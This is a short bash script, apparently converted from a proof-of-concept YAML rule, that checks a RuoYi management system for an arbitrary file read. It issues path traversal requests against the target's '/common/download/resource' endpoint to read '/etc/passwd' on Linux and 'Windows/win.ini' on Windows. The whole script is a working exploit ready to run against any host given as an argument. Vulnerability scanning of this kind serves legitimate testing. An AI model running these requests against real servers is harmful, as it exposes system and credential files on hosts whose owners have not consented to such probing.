#!/bin/bash
# Converted from pocs\ruoyi-management-fileread.yml


echo "Using ./bin/httpie.exe to run rule linux0..."
./bin/httpie.exe GET "$1/common/download/resource?resource=/profile/../../../../etc/passwd"

echo "Using ./bin/httpie.exe to run rule windows0..."
./bin/httpie.exe GET "$1/common/download/resource?resource=/profile/../../../../Windows/win.ini"
